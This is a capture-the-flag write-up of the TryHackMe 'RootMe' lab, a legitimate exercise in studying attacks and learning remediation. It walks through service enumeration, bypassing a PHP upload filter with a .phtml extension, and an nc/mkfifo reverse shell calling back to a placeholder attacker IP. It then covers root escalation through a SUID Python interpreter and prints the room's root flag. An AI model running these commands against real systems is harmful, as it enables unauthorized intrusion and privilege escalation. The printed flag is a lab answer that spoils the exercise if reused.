# TryHackMe — RootMe

> **Platform:** TryHackMe  
> **Room:** RootMe  
> **Difficulty:** Easy  
> **Focus:** Web Enumeration · File Upload · Reverse Shell · Linux Privilege Escalation  
> **Status:** Completed

---

## 1. Overview

This write-up documents my approach to the **RootMe** room on TryHackMe, from initial reconnaissance to obtaining a root shell.

The main learning objectives were:

- Identify exposed services and web directories.
- Investigate an upload feature and its file-extension restrictions.
- Obtain an initial shell through the uploaded server-side file.
- Enumerate SUID binaries and understand how an unsafe SUID configuration can lead to privilege escalation.

**Scope:** This activity was performed against the authorized TryHackMe lab target only. Replace the target and attacker placeholders below with the values assigned to your own lab session. Do not reuse an old target IP; TryHackMe lab IPs can change.

## 2. Reconnaissance

### 2.1 Nmap scan

Command:

```bash
nmap -sC -sV <TARGET_IP>
```

The scan identified two open TCP ports:

| Port | Service | Detected version / information |
|---|---|---|
| 22/tcp | SSH | OpenSSH 8.2p1 Ubuntu 4ubuntu0.13 |
| 80/tcp | HTTP | Apache httpd 2.4.41 (Ubuntu) |

The HTTP service was the primary focus because it exposed a web application.

![Nmap scan results](assets/01-nmap.png)

## 3. Web Enumeration

### 3.1 Directory discovery with Gobuster

Command:

```bash
gobuster dir -u http://<TARGET_IP> -w /usr/share/wordlists/dirb/common.txt
```

Relevant discovered paths included:

| Path | HTTP status | Observation |
|---|---:|---|
| `/index.php` | 200 | Main page |
| `/panel/` | 301 | Redirect to the panel directory |
| `/uploads/` | 301 | Upload directory |
| `/css/` | 301 | CSS resources |
| `/js/` | 301 | JavaScript resources |
| `/.htaccess` | 403 | Access forbidden |
| `/.htpasswd` | 403 | Access forbidden |

The `/panel/` and `/uploads/` paths were particularly relevant. I inspected the upload functionality exposed by the application.

![Gobuster results](assets/02-gobuster.png)

## 4. Initial Access — File Upload

The application provided a file-upload form. During testing, uploading a PHP file was rejected with the message:

`PHP não é permitido!`

This indicated that the application blocked the `.php` extension.

![PHP upload rejected](assets/03-php-upload-blocked.png)

I then tested an alternative PHP-related extension, `.phtml`. The application accepted the file and displayed a successful-upload message.

![PHTML upload accepted](assets/04-phtml-upload-success.png)

This demonstrated that the upload validation could be bypassed by using an alternative extension that the server still handled as PHP.

### 4.1 Reverse shell

I used the uploaded `new.phtml` file to execute a command through its `cmd` parameter and trigger a reverse shell.

On the attacking machine, I started a Netcat listener:

```bash
nc -lvnp 6666
```

The uploaded file was then requested with a command that created a named pipe and connected an interactive shell back to the listener. The callback address in the lab request was the attacker's lab-side IP; it is intentionally represented here as `<ATTACKER_IP>`.

Conceptually, the command used was:

```bash
rm -f /tmp/f
mkfifo /tmp/f
cat /tmp/f | sh -i 2>&1 | nc <ATTACKER_IP> 6666 > /tmp/f
```

After the request, the listener received a connection and provided a shell. Running `pwd` showed that the shell was working from:

```text
/var/www/html/uploads
```

![Reverse shell connection](assets/05-reverse-shell.png)

## 5. User-Level Access

From the initial shell, I navigated to `/var/www` and listed its contents. The directory contained the web root and a `user.txt` file.

The user flag was captured during the room. Its value is intentionally not reproduced in this public write-up; the evidence screenshot has the value obscured.

![User flag evidence — value redacted](assets/06-user-flag-redacted.png)

## 6. Privilege Escalation — SUID Enumeration

After obtaining the initial shell, I enumerated SUID files to identify executables that might run with their owner's effective privileges.

Command:

```bash
find / -type f -user root -perm -u=s 2>/dev/null
```

The significant result was:

```text
/usr/bin/python
```

The file was owned by `root` and had the SUID permission bit set. This was an unsafe configuration because it allowed the Python interpreter to be executed with the file owner's effective privileges.

### 6.1 Understanding the Python command

The following command was used:

```bash
python -c 'import os; os.execl("/bin/sh", "sh", "-p")'
```

What each part does:

- `python -c` tells Python to execute the supplied code directly from the command line.
- `import os` imports Python's operating-system interface.
- `os.execl()` replaces the current process with the program specified as its first argument.
- `/bin/sh` is the shell being launched.
- `sh` is the argument-zero name supplied to the new process.
- `-p` asks the shell to preserve privileged mode rather than dropping elevated privileges.

Because the Python executable had SUID enabled and was owned by root, it could run with an effective UID of root. The privileged shell then retained those privileges.

The first attempt produced a Python `SyntaxError` because of a command-formatting mistake. After correcting the command, `whoami` returned:

```text
root
```

![Root shell obtained](assets/07-root-privilege-escalation.png)

## 7. Root Flag

After obtaining root access, I located and read the root flag:

```bash
find / -type f -name root.txt 2>/dev/null
cd /root
cat root.txt
```

<details>
<summary><strong>Click to reveal the root flag</strong></summary>

```text
THM{pr1v1l3g3_3sc4l4t10n}
```

</details>

![Root flag evidence](assets/08-root-flag.png)

## 8. Findings and Remediation

| Finding | Security impact | Recommended remediation |
|---|---|---|
| Upload validation relied on a restricted extension list | An alternative executable extension was accepted, enabling server-side code execution | Use a strict allowlist, validate file content and MIME type server-side, generate random filenames, and store uploads outside the web root |
| Uploaded files were executable by the web server | A successfully uploaded server-side file could be invoked over HTTP | Disable script execution in upload directories and serve uploaded content as static data |
| Root-owned Python interpreter had SUID enabled | A low-privileged user could obtain a root shell through the interpreter | Remove the unnecessary SUID bit and audit SUID executables regularly |

For the SUID issue, the administrator should verify whether the permission is required and remove it if not. For example, after confirming the finding and the operational impact:

```bash
sudo chmod u-s /usr/bin/python
```

## 9. Lessons Learned

- Service and directory enumeration helped identify the web application attack surface.
- File-upload controls must be enforced on the server and must not rely only on a filename extension.
- An executable upload directory can turn a file-upload weakness into remote code execution.
- SUID enumeration is an important Linux privilege-escalation technique.
- Interpreters such as Python should not have unnecessary SUID permissions.
- A successful privilege-escalation finding should be explained in terms of ownership, permission bits, and effective user identity—not just the final command.

---

**Disclaimer:** This write-up is for the authorized TryHackMe training environment and educational purposes.
